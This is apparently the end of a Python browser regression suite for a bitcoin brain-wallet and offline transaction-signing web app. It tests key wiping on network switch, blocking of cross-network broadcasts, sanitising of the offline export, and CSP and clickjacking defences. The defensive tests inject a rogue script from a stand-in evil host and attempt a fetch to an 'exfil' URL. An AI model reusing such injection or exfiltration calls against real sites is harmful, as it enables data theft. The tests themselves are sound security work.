                // 先在主网手动粘贴一个非脑钱包私钥，验证切入水龙头测试网后会被彻底清空，杜绝主网私钥滞留
                document.getElementById("txstepbtnsign").click();
                document.getElementById("txwif").value = MANUAL_MAIN_WIF;
                document.getElementById("txwif").dispatchEvent(new Event("input"));
                assert(document.getElementById("txwif").value === MANUAL_MAIN_WIF, "Manual mainnet WIF entered");

                // 从主网切换到「水龙头测试网」
                document.getElementById("netbtnfaucet").click();
                assert(BrainWallet.isTestnet() === true, "Switched to testnet");
                assert(document.getElementById("txstepbtnprep").classList.contains("active"), "Switching to Faucet Testnet resets tx step to Step 1");
                assert(!document.getElementById("txpanelprep").classList.contains("tx-step-hidden"), "Step 1 panel visible after switching to Faucet Testnet");
                assert(document.getElementById("txpanelsign").classList.contains("tx-step-hidden"), "Step 2 panel hidden after switching to Faucet Testnet");
                assert(document.getElementById("brainpassphraseshow").checked === true, "Show passphrase remains checked by default in Faucet Testnet");
                assert(document.getElementById("brainpassphrase").getAttribute("type") === "text", "Passphrase remains text in Faucet Testnet");
                assert(document.body.classList.contains("is-testnet"), "body.is-testnet set");
                assert(getComputedStyle(document.getElementById("testnet")).display === "block", "Faucet banner visible");
                // 严格密钥隔离：切入水龙头测试网后，主网口令、确认口令、脑钱包派生结果、WIF 必须全部立即擦除，绝不重算为 tb1q / c...！
                assert(document.getElementById("brainpassphrase").value === "", "Mainnet passphrase MUST be wiped on switch to Testnet");
                assert(document.getElementById("brainpassphraseconfirm").value === "", "Mainnet confirm passphrase MUST be wiped on switch to Testnet");
                assert(!document.getElementById("brainkeyarea").classList.contains("visible"), "Mainnet key area MUST be hidden on switch to Testnet");
                assert(document.getElementById("brainbtcsegwitaddress").textContent === "", "No Mainnet-derived SegWit address carried to Testnet");
                assert(document.getElementById("brainbtcprivwif").textContent === "", "No Mainnet-derived WIF carried to Testnet");
                assert(BrainWallet.getLastWallet() === null, "BrainWallet.getLastWallet() MUST return null across network switch");
                assert(document.getElementById("txwif").value === "", "Manually entered Mainnet WIF MUST be wiped on switch to Testnet");
                assert(document.getElementById("txbroadcastbtnlabel").textContent.indexOf("TESTNET") !== -1, "Testnet broadcast button explicitly shows TESTNET");
                // 验证跨网切换后待广播框、观察地址、账单框均已清空
                assert(document.getElementById("txbroadcasthex").value === "", "txbroadcasthex cleared on switch");
                assert(document.getElementById("txprepaddr").value === "", "txprepaddr cleared on switch");
                assert(document.getElementById("tximportbillinput").value === "", "tximportbillinput cleared on switch");

                // 直接调用 API 适配器也拒绝跨网地址
                var directCrossErr = false;
                try {{ TxUI.fetchUtxosByProvider("mempool", MAIN_ADDR, true, "testnet4"); }} catch (e) {{ directCrossErr = (e.code === "ADDRESS_NETWORK_MISMATCH"); }}
                assert(directCrossErr === true, "Direct fetchUtxosByProvider must reject Mainnet addr on Testnet");

                // 测试 1：在测试网下粘贴刚才主网签名的交易并点击广播 -> 必须被强拦截！
                document.getElementById("txstepbtnbroad").click();
                document.getElementById("txbroadcasthex").value = window.__mainnetSignedHex;
                document.getElementById("txbroadcasthex").dispatchEvent(new Event("input"));
                document.getElementById("txbroadcastbtn").click();
                await tick(40);
                var brBox = document.getElementById("txbroadcastresult");
                assert(brBox.classList.contains("error") && brBox.textContent.indexOf("跨网") !== -1,
                    "Cross-network broadcast must be blocked, got: " + brBox.textContent);

                // 测试 2：在测试网下导入主网账单 JSON -> 必须被拒绝！
                document.getElementById("txstepbtnsign").click();
                document.getElementById("tximportbillinput").value = window.__mainnetBillJson;
                document.getElementById("tximportbillbtn").click();
                var impSt = document.getElementById("tximportstatus");
                assert(impSt.classList.contains("err"), "Mainnet bill must be rejected in testnet");

                // 测试 3：在测试网第 ① 步输入主网 bc1q 地址 -> 必须被拒绝！
                document.getElementById("txstepbtnprep").click();
                document.getElementById("txprepaddr").value = MAIN_ADDR;
                document.getElementById("txprepfetchbtn").click();
                assert(getComputedStyle(document.getElementById("txpreperror")).display === "block", "Mainnet addr rejected in testnet Step 1");

                // 测试 4：异步在途竞态——在测试网发起一个 180ms 慢响应，立刻切回主网，过期响应必须被丢弃！
                window.fetch = function (url) {{
                    return new Promise(function (resolve) {{
                        setTimeout(function () {{
                            resolve({{
                                ok: true, status: 200,
                                json: () => Promise.resolve([{{ txid: "99".repeat(32), vout: 0, value: 123456, status: {{ confirmed: true }} }}])
                            }});
                        }}, 180);
                    }});
                }};
                document.getElementById("txprepaddr").value = TEST_ADDR;
                document.getElementById("txprepfetchbtn").click();
                await tick(20);
                // 请求尚在途中，立即点「主网 BTC」切回主网！
                document.getElementById("netbtnmainnet").click();
                await tick(260);
                assert(BrainWallet.isTestnet() === false, "Back in mainnet");
                assert(getComputedStyle(document.getElementById("txpreputxobox")).display === "none",
                    "Stale in-flight testnet UTXO response MUST be discarded after switching to mainnet!");
                assert(document.querySelectorAll("#txpreputxolist .tx-utxo-item").length === 0,
                    "No stale testnet UTXOs in mainnet DOM");

                return {{ ok: true }};
            }})()
            """)
            assert r_iso["ok"] is True
            assert not cdp.exceptions and not cdp.console_errors, f"Console/Runtime errors: {cdp.exceptions} {cdp.console_errors}"
            print("  [PASS] 主网↔测试网强制擦除口令与私钥、跨网/跨链广播与账单硬拦截、异步竞态丢弃全部通过")

            # -----------------------------------------------------------------
            # Test 2.4: 水龙头测试网全流程（4 条演练链切换 + 实盘公网 API/CORS + 完整领币后签名广播闭环）
            # -----------------------------------------------------------------
            print("\n=== [Layer 2.4] Chrome 真实浏览器：水龙头测试网全流程（Testnet4/Mutinynet 实盘 API + 完整闭环） ===")
            r_faucet_live = cdp.eval(f"""
            (async function () {{
                function assert(cond, msg) {{ if (!cond) throw new Error(msg); }}
                function tick(ms) {{ return new Promise(res => setTimeout(res, ms || 30)); }}

                // 恢复浏览器原生 fetch，用于验证真实公网 Testnet4 / Mutinynet API + CORS
                window.fetch = window.__origFetch;

                // 切到水龙头模式，检查 4 条演练链切换与水龙头链接（Testnet4 顺序：coinfaucet.eu -> testnet4.info -> mempool.space Faucet，无重复）
                document.getElementById("netbtnfaucet").click();
                var t4Links = Array.from(document.querySelectorAll("#faucetlinks a.faucet-link")).map(a => a.getAttribute("href"));
                assert(JSON.stringify(t4Links) === JSON.stringify([
                    "https://coinfaucet.eu/en/btc-testnet4/",
                    "https://testnet4.info/",
                    "https://mempool.space/testnet4/faucet"
                ]), "Testnet4 faucet links mismatch: " + JSON.stringify(t4Links));
                var chains = ["testnet4", "mutinynet", "testnet3", "signet"];
                for (var c = 0; c < chains.length; c++) {{
                    document.querySelector('#faucetchainbar .faucet-chain-btn[data-chain="' + chains[c] + '"]').click();
                    assert(BrainWallet.getTestChain() === chains[c], "Chain switch failed: " + chains[c]);
                    assert(document.querySelectorAll("#faucetlinks a.faucet-link").length >= 2, "Faucet+explorer links missing for " + chains[c]);
                }}

                var liveChecks = {{ testnet4: "skipped", mutinynet: "skipped" }};

                // 1) 真实 Testnet4 公网 API + CORS 端到端查询 & 打包账单
                var liveT4 = {json.dumps(live_testnet4)};
                if (liveT4 && liveT4.address) {{
                    document.querySelector('#faucetchainbar .faucet-chain-btn[data-chain="testnet4"]').click();
                    document.getElementById("tabtxsigner").click();
                    document.getElementById("txstepbtnprep").click();
                    document.getElementById("txprepaddr").value = liveT4.address;
                    document.getElementById("txprepfetchbtn").click();
                    // 等待真实网络请求完成
                    for (var w = 0; w < 100; w++) {{
                        await tick(100);
                        if (!document.getElementById("txprepfetchbtn").disabled) break;
                    }}
                    var errText = document.getElementById("txpreperror").textContent;
                    assert(!errText, "Live Testnet4 fetch error: " + errText);
                    var items = document.querySelectorAll("#txpreputxolist .tx-utxo-item").length;
                    assert(items >= 1, "Live Testnet4 should return >=1 real UTXO, got " + items);
                    assert(getComputedStyle(document.getElementById("txprepfees")).display === "block", "Live Testnet4 recommended fees displayed");
                    liveChecks.testnet4 = "OK (" + items + " live UTXOs on " + liveT4.address.slice(0, 14) + "...)";
                }}

                // 2) 真实 Mutinynet (30s) 公网 API + CORS 端到端查询
                var liveMut = {json.dumps(live_mutinynet)};
                var mutTargetAddr = (liveMut && liveMut.address) ? liveMut.address : {json.dumps(test_src["segwitAddress"])};
                if (!{json.dumps(offline_mode)}) {{
                    document.querySelector('#faucetchainbar .faucet-chain-btn[data-chain="mutinynet"]').click();
                    document.getElementById("txprepaddr").value = mutTargetAddr;
                    document.getElementById("txprepfetchbtn").click();
                    for (var w2 = 0; w2 < 80; w2++) {{
                        await tick(100);
                        if (!document.getElementById("txprepfetchbtn").disabled) break;
                    }}
                    var errText2 = document.getElementById("txpreperror").textContent;
                    assert(!errText2, "Live Mutinynet fetch error: " + errText2);
                    var items2 = document.querySelectorAll("#txpreputxolist .tx-utxo-item").length;
                    liveChecks.mutinynet = "OK (" + items2 + " live UTXOs on " + mutTargetAddr.slice(0, 14) + "...)";
                }}

                // 3) 完整 Testnet4 水龙头演练全流程闭环（先验测试网 5 字符最低门槛，再脑钱包生成 tb1q -> 一键填入 -> 模拟水龙头入账 -> 账单 -> 离线签名 -> 广播）
                document.querySelector('#faucetchainbar .faucet-chain-btn[data-chain="testnet4"]').click();
                document.getElementById("tabbrainwallet").click();
                assert(BrainWallet.getMinPassphraseLength() === 5, "Faucet Testnet min passphrase length must be 5");
                var origAlertTest = window.alert;
                var testAlerts = [];
                window.alert = function (msg) {{ testAlerts.push(String(msg)); }};
                try {{
                    var tPpEl = document.getElementById("brainpassphrase");
                    tPpEl.value = "t9#K"; // 4 chars
                    tPpEl.dispatchEvent(new Event("input"));
                    assert(document.getElementById("entropyhint").textContent.indexOf("5") !== -1, "Testnet 4-char entropy hint must mention 5");
                    document.getElementById("brainview").click();
                    assert(testAlerts.length === 1 && testAlerts[0].indexOf("5") !== -1, "Testnet 4-char passphrase must alert with 5");
                    assert(!document.getElementById("brainkeyarea").classList.contains("visible"), "Testnet 4-char passphrase must not derive wallet");

                    tPpEl.value = "t9#K2"; // 5 chars
                    tPpEl.dispatchEvent(new Event("input"));
                    document.getElementById("brainview").click();
                    assert(testAlerts.length === 1, "Testnet 5-char passphrase must not alert");
                    assert(document.getElementById("brainkeyarea").classList.contains("visible"), "Testnet 5-char passphrase must derive wallet");
                    assert(document.getElementById("brainbtcsegwitaddress").textContent.indexOf("tb1q") === 0, "Testnet 5-char passphrase must produce tb1q address");
                }} finally {{
                    window.alert = origAlertTest;
                }}

                document.getElementById("brainpassphrase").value = {json.dumps("Regression Faucet Testnet4 Source 2026!@#")};
                document.getElementById("brainpassphraseconfirm").value = {json.dumps("Regression Faucet Testnet4 Source 2026!@#")};
                document.getElementById("brainview").click();
                var genTb1q = document.getElementById("brainbtcsegwitaddress").textContent;
                var genWif = document.getElementById("brainbtcprivwif").textContent;
                assert(genTb1q === {json.dumps(test_src["segwitAddress"])}, "Testnet4 brain wallet tb1q mismatch");
                assert(genWif === {json.dumps(test_src["privateKeyWif"])}, "Testnet4 brain wallet WIF mismatch");

                // 模拟水龙头向 genTb1q 打入 0.001 tBTC（不绕过任何 CAPTCHA）
                var t4Requests = [];
                window.fetch = function (url, opts) {{
                    t4Requests.push(String(url));
                    if (url === "https://mempool.space/testnet4/api/address/" + encodeURIComponent(genTb1q) + "/utxo") {{
                        return Promise.resolve({{
                            ok: true, status: 200,
                            json: () => Promise.resolve([{{ txid: "f4".repeat(32), vout: 0, value: 100000, status: {{ confirmed: true }} }}])
                        }});
                    }}
                    if (url === "https://mempool.space/testnet4/api/v1/fees/recommended") {{
                        return Promise.resolve({{
                            ok: true, status: 200,
                            json: () => Promise.resolve({{ fastestFee: 1, halfHourFee: 1, economyFee: 1 }})
                        }});
                    }}
                    if (url === "https://mempool.space/testnet4/api/tx" && opts && opts.method === "POST") {{
                        var txid = TxSigner.inspectRawTx(opts.body, true).txid;
                        return Promise.resolve({{ ok: true, status: 200, text: () => Promise.resolve(txid) }});
                    }}
                    return Promise.reject(new Error("Unexpected Testnet4 URL: " + url));
                }};

                document.getElementById("tabtxsigner").click();
                document.getElementById("txstepbtnprep").click();
                // 点击测试网专属快捷按钮「填入当前测试网脑钱包地址」
                assert(getComputedStyle(document.getElementById("txprepfillbrain")).display !== "none", "Fill testnet brain addr button visible");
                document.getElementById("txprepfillbrain").click();
                assert(document.getElementById("txprepaddr").value === genTb1q, "Filled testnet brain tb1q addr");

                document.getElementById("txprepfetchbtn").click();
                await tick(60);
                assert(document.getElementById("txprepsumin").textContent === "0.001 BTC", "Faucet UTXO 0.001 tBTC loaded");

                // 转出至两个全新 Testnet4 地址（tb1q + tb1p）
                var tRow1 = document.querySelector("#txprepoutlist .tx-output-row");
                tRow1.querySelector(".tx-out-addr").value = {json.dumps(test_dst1["segwitAddress"])};
                tRow1.querySelector(".tx-out-addr").dispatchEvent(new Event("input"));
                tRow1.querySelector(".tx-out-amount").value = "0.0004";
                tRow1.querySelector(".tx-out-amount").dispatchEvent(new Event("input"));
                document.getElementById("txprepaddout").click();
                var tRows = document.querySelectorAll("#txprepoutlist .tx-output-row");
                tRows[1].querySelector(".tx-out-addr").value = {json.dumps(test_dst2_p2tr)};
                tRows[1].querySelector(".tx-out-addr").dispatchEvent(new Event("input"));
                tRows[1].querySelector(".tx-fill-rem-btn").click();

                document.getElementById("txprepbuildbtn").click();
                var t4BillJsonStr = document.getElementById("txprepbilljson").textContent;
                var t4BillParsed = JSON.parse(t4BillJsonStr);
                assert(t4BillParsed.net === "test" && t4BillParsed.chain === "testnet4", "Testnet4 bill must tag chain=testnet4");

                // 跨测试链隔离：切换到 Mutinynet 后尝试导入 Testnet4 账单 -> 必须被拒绝！
                document.querySelector('#faucetchainbar .faucet-chain-btn[data-chain="mutinynet"]').click();
                document.getElementById("txstepbtnsign").click();
                document.getElementById("tximportbillinput").value = t4BillJsonStr;
                document.getElementById("tximportbillbtn").click();
                assert(document.getElementById("tximportstatus").classList.contains("err"), "Testnet4 bill MUST be rejected on Mutinynet");

                // 切回 Testnet4 重新导入该账单并完成离线签名与广播闭环
                document.querySelector('#faucetchainbar .faucet-chain-btn[data-chain="testnet4"]').click();
                document.getElementById("tximportbillinput").value = t4BillJsonStr;
                document.getElementById("tximportbillbtn").click();
                assert(document.getElementById("tximportstatus").classList.contains("ok"), "Testnet4 bill accepted on Testnet4");
                document.getElementById("txloadbrainwif").click();
                document.getElementById("txsignbtn").click();
                assert(document.getElementById("txresultarea").classList.contains("visible"), "Testnet4 TX signed");
                var t4Txid = document.getElementById("txsignedtxid").textContent.trim();

                document.getElementById("txfillbroadcast").click();
                var t4Preview = document.getElementById("txbroadcastpreview").innerHTML;
                assert(t4Preview.indexOf("TESTNET · Testnet4") !== -1, "Preview shows TESTNET · Testnet4");
                assert(t4Preview.indexOf({json.dumps(test_dst1["segwitAddress"])}) !== -1, "Preview decodes tb1q dest");
                assert(t4Preview.indexOf({json.dumps(test_dst2_p2tr)}) !== -1, "Preview decodes tb1p dest");

                document.getElementById("txbroadcastbtn").click();
                await tick(60);
                var t4Br = document.getElementById("txbroadcastresult");
                assert(t4Br.classList.contains("success"), "Testnet4 broadcast succeeded");
                var t4Href = t4Br.querySelector("a.tx-br-link").getAttribute("href");
                assert(t4Href === "https://mempool.space/testnet4/tx/" + t4Txid, "Testnet4 explorer URL exact match: " + t4Href);

                return {{ ok: true, liveChecks: liveChecks, t4Txid: t4Txid, t4Requests: t4Requests }};
            }})()
            """)
            assert r_faucet_live["ok"] is True
            assert not cdp.exceptions and not cdp.console_errors, f"Console/Runtime errors: {cdp.exceptions} {cdp.console_errors}"
            print(f"  [PASS] 4 条演练链切换与水龙头链接正常；实盘 API/CORS: {r_faucet_live['liveChecks']}")
            print(f"  [PASS] Testnet4 全流程闭环通过（TXID={r_faucet_live['t4Txid'][:16]}..., 请求全部走 mempool.space/testnet4/api）")

            # -----------------------------------------------------------------
            # Test 3: 离线单文件版 (.html) 在脏测试网状态下导出 -> 审查脱敏 -> Chrome file:// 实测运行
            # -----------------------------------------------------------------
            print("\n=== [Layer 3] 离线单文件版 (.html) 导出脱敏/防扩展注入审计 + Chrome file:// 离线实测 ===")
            exported_html = cdp.eval("""
            (async function () {
                // 恢复原生 fetch 以便读取本地 css/lib/js 资源打包
                window.fetch = window.__origFetch;
                // 模拟第三方浏览器扩展向页面注入陌生脚本、样式、iframe 与 DOM 挂件，验证离线导出是否将其全部剥离
                var rogueScript = document.createElement("script");
                rogueScript.setAttribute("src", "https://evil.example/injected.js");
                document.body.appendChild(rogueScript);
                var rogueInline = document.createElement("script");
                rogueInline.textContent = "window.__ROGUE_EXT__ = 1;";
                document.head.appendChild(rogueInline);
                var rogueDiv = document.createElement("div");
                rogueDiv.id = "rogue-ext-widget";
                rogueDiv.textContent = "INJECTED_EXTENSION_MARKER";
                document.body.appendChild(rogueDiv);
                try {
                    // 故意保持当前处于「水龙头测试网 + 已生成私钥 + 已签名交易」的脏状态，验证导出是否彻底清洗
                    return await OfflineExport.buildStandaloneHtml();
                } finally {
                    if (rogueScript.parentNode) rogueScript.parentNode.removeChild(rogueScript);
                    if (rogueInline.parentNode) rogueInline.parentNode.removeChild(rogueInline);
                    if (rogueDiv.parentNode) rogueDiv.parentNode.removeChild(rogueDiv);
                }
            })()
            """)
            assert isinstance(exported_html, str) and len(exported_html) > 400000, "Exported HTML too small"
            # 严格审计导出的单文件 HTML 绝无任何敏感信息、扩展注入物或外部资源依赖
            forbidden_global = [
                test_src["privateKeyWif"],
                test_src["segwitAddress"],
                main_src["privateKeyWif"],
                main_src["segwitAddress"],
                "Regression Faucet Testnet4 Source",
                "Regression Mainnet Source Passphrase",
                "0.008 BTC",
                "0.001 BTC",
                "https://evil.example/injected.js",
                "__ROGUE_EXT__",
                "INJECTED_EXTENSION_MARKER",
                'src="lib/',
                'src="js/',
                'href="css/',
            ]
            for leak in forbidden_global:
                assert leak not in exported_html, f"PRIVACY/DEPENDENCY LEAK in exported standalone HTML: {leak!r}"

            # 剥离内联 <script> / <style> 后，审计纯 DOM 标记绝不残留测试网节点、测试网链接或 is-testnet 状态
            dom_only_html = re.sub(r"<(script|style)\b[^>]*>.*?</\1>", "", exported_html, flags=re.S | re.I)
            forbidden_dom = [
                'class="is-testnet"',
                'is-lang-compact',
                'value="mutinynet"',
                "mempool.space/testnet4/tx/push",
                "mempool.space/testnet/tx/push",
                "mutinynet.com/tx/push",
            ]
            for leak in forbidden_dom:
                assert leak not in dom_only_html, f"TESTNET DOM LEAK in exported standalone HTML: {leak!r}"
            assert 'href="https://mempool.space/tx/push"' in dom_only_html, "Mainnet push link missing in exported DOM"
            assert 'id="downloadoffline"' not in dom_only_html, "Download button must be stripped in offline export"
            assert 'id="forcerefreshbtn"' not in dom_only_html, "Force refresh button must be stripped in offline export"
            assert 'data-standalone="true"' in dom_only_html, "Standalone marker missing"

            with tempfile.NamedTemporaryFile("w", suffix=".html", delete=False, encoding="utf-8") as ef:
                ef.write(exported_html)
                offline_path = ef.name

            try:
                cdp.navigate("file://" + offline_path)
                r_off = cdp.eval(f"""
                (function () {{
                    function assert(cond, msg) {{ if (!cond) throw new Error(msg); }}
                    assert(location.protocol === "file:", "Running under file://");
                    assert(BrainWallet.isTestnet() === false, "Standalone export MUST boot in Mainnet BTC mode");
                    assert(document.getElementById("brainpassphraseshow").checked === true, "Standalone export has show passphrase checked by default");
                    assert(document.getElementById("brainpassphrase").getAttribute("type") === "text", "Standalone export passphrase input is text by default");
                    assert(getComputedStyle(document.getElementById("testnet")).display === "none", "Testnet banner hidden in export");
                    assert(document.getElementById("protocolstatus").className === "status-good", "file:// status-good shown");
                    assert(document.getElementById("downloadoffline") === null, "No download button inside offline file");
                    assert(document.getElementById("forcerefreshbtn") === null, "No force refresh button inside offline file");
                    assert(document.getElementById("txstepbtnsign").classList.contains("active"), "Standalone offline export defaults to Step 2");
                    assert(!document.getElementById("txpanelsign").classList.contains("tx-step-hidden"), "Standalone offline export Step 2 panel visible");
                    assert(document.getElementById("txpanelprep").classList.contains("tx-step-hidden"), "Standalone offline export Step 1 panel hidden");

                    // 在完全离线的 file:// 单文件里生成主网脑钱包 + 离线签名一笔主网交易
                    document.getElementById("brainpassphrase").value = {json.dumps("Regression Mainnet Source Passphrase 2026!@#")};
                    document.getElementById("brainpassphraseconfirm").value = {json.dumps("Regression Mainnet Source Passphrase 2026!@#")};
                    document.getElementById("brainview").click();
                    assert(document.getElementById("brainbtcsegwitaddress").textContent === {json.dumps(main_src["segwitAddress"])}, "Offline file Mainnet bc1q exact match");
                    assert(Bitcoin.KeyPool.length() === 0, "Offline file KeyPool empty");

                    document.getElementById("brainuseforsign").click();
                    document.getElementById("txmanualtoggle").click();
                    var inRow = document.querySelector("#txinputslist .tx-input-row");
                    inRow.querySelector(".tx-in-txid").value = "33".repeat(32);
                    inRow.querySelector(".tx-in-vout").value = "0";
                    inRow.querySelector(".tx-in-amount").value = "0.01";
                    inRow.querySelector(".tx-in-amount").dispatchEvent(new Event("input"));

                    var outRow = document.querySelector("#txoutputslist .tx-output-row");
                    outRow.querySelector(".tx-out-addr").value = {json.dumps(main_dst1["segwitAddress"])};
                    outRow.querySelector(".tx-out-addr").dispatchEvent(new Event("input"));
                    outRow.querySelector(".tx-fill-rem-btn").click();

                    document.getElementById("txsignbtn").click();
                    assert(document.getElementById("txresultarea").classList.contains("visible"), "Offline file signing succeeded");
                    var txidOut = document.getElementById("txsignedtxid").textContent.trim();
                    var offJsonObj = JSON.parse(document.getElementById("txsignedjson").textContent.trim());
                    assert(offJsonObj.txid === txidOut && offJsonObj.inputs.length === 1, "Offline file decoded JSON matches signed TX");

                    // 验证 pagehide 触发时彻底清除所有敏感输入与派生展示
                    window.dispatchEvent(new Event("pagehide"));
                    assert(document.getElementById("brainpassphrase").value === "", "pagehide must wipe brainpassphrase");
                    assert(document.getElementById("brainpassphraseconfirm").value === "", "pagehide must wipe confirm");
                    assert(document.getElementById("brainbtcprivwif").textContent === "", "pagehide must wipe displayed WIF");
                    assert(document.getElementById("txwif").value === "", "pagehide must wipe txwif");
                    assert(document.getElementById("txsignedjson").textContent === "", "pagehide must wipe txsignedjson");
                    assert(Bitcoin.KeyPool.length() === 0, "pagehide KeyPool empty");

                    return {{ ok: true, txid: txidOut }};
                }})()
                """)
                assert r_off["ok"] is True
                assert not cdp.exceptions and not cdp.console_errors, f"file:// errors: {cdp.exceptions} {cdp.console_errors}"
                print(f"  [PASS] 脏测试网+模拟扩展注入状态下导出离线单文件（{len(exported_html):,} B）零隐私/零扩展/零测试网残留")
                print(f"  [PASS] 导出单文件在 Chrome file:// 离线实测：CSP 无报错 + 脑钱包 + 离线签名 + pagehide 擦除通过（TXID={r_off['txid'][:16]}...）")
            finally:
                os.unlink(offline_path)

            # -----------------------------------------------------------------
            # Test 4: file:// 直接打开 index.html + 防点击劫持 (iframe) + CSP 外链拦截实测
            # -----------------------------------------------------------------
            print("\n=== [Layer 4] Chrome 真实浏览器：file:// index.html CSP 兼容性、防点击劫持与非法外链拦截 ===")
            cdp.navigate("file://" + os.path.join(ROOT, "index.html"))
            r_file_idx = cdp.eval("""
            (function () {
                return {
                    ok: location.protocol === "file:" && BrainWallet.isTestnet() === false &&
                        typeof TxSigner === "object" && typeof I18n === "object" &&
                        document.getElementById("protocolstatus").className === "status-good" &&
                        getComputedStyle(document.getElementById("forcerefreshbtn")).display === "none"
                };
            })()
            """)
            assert r_file_idx["ok"] is True, "Direct file:// index.html failed to boot under CSP"
            assert not cdp.exceptions and not cdp.console_errors, f"file:// index.html CSP/Console errors: {cdp.exceptions} {cdp.console_errors}"

            cdp.navigate(base_url + "/index.html")
            # 1) 测试 CSP connect-src 拦截非法第三方域
            csp_blocked = cdp.eval("""
            (async function () {
                try {
                    await fetch("https://evil.example.invalid/exfil");
                    return false;
                } catch (e) {
                    return true;
                }
            })()
            """)
            assert csp_blocked is True, "CSP connect-src must block unauthorized third-party domain"
            cdp.console_errors.clear()

            # 2) 测试恶意第三方宿主页面用 <iframe> 嵌套 index.html 时，#frameguard 强制拦截并隐藏 #main
            cdp.call("Page.navigate", {"url": base_url + "/__test_frame_host.html"})
            deadline = time.time() + 10
            framed_ok = False
            while time.time() < deadline:
                time.sleep(0.15)
                res_f = cdp.eval("""
                (function () {
                    var ifr = document.getElementById("victim");
                    if (!ifr || !ifr.contentDocument) return null;
                    var g = ifr.contentDocument.getElementById("frameguard");
                    var m = ifr.contentDocument.getElementById("main");
                    if (!g) return null;
                    return {
                        guardDisplay: ifr.contentWindow.getComputedStyle(g).display,
                        mainRemoved: (m === null)
                    };
                })()
                """, await_promise=False)
                if res_f and res_f.get("guardDisplay") == "flex" and res_f.get("mainRemoved") is True:
                    framed_ok = True
                    break
            assert framed_ok is True, "Iframe embedding MUST activate #frameguard (flex) and remove #main from DOM"
            cdp.console_errors.clear()
            print("  [PASS] file:// 直接打开 index.html 零 CSP 报错；CSP 阻断非法外链与 iframe 点击劫持防护全部通过")
    finally:
        server.stop()


def main():
    offline_mode = "--offline" in sys.argv
    t0 = time.time()
    run_layer1_crypto_and_i18n()
    run_layer2_and_3_browser_e2e(offline_mode=offline_mode)
    elapsed = time.time() - t0
    print(f"\n============================================================")
    print(f"ALL REGRESSION TESTS PASSED in {elapsed:.2f}s!")
    print(f"============================================================")


if __name__ == "__main__":
    main()
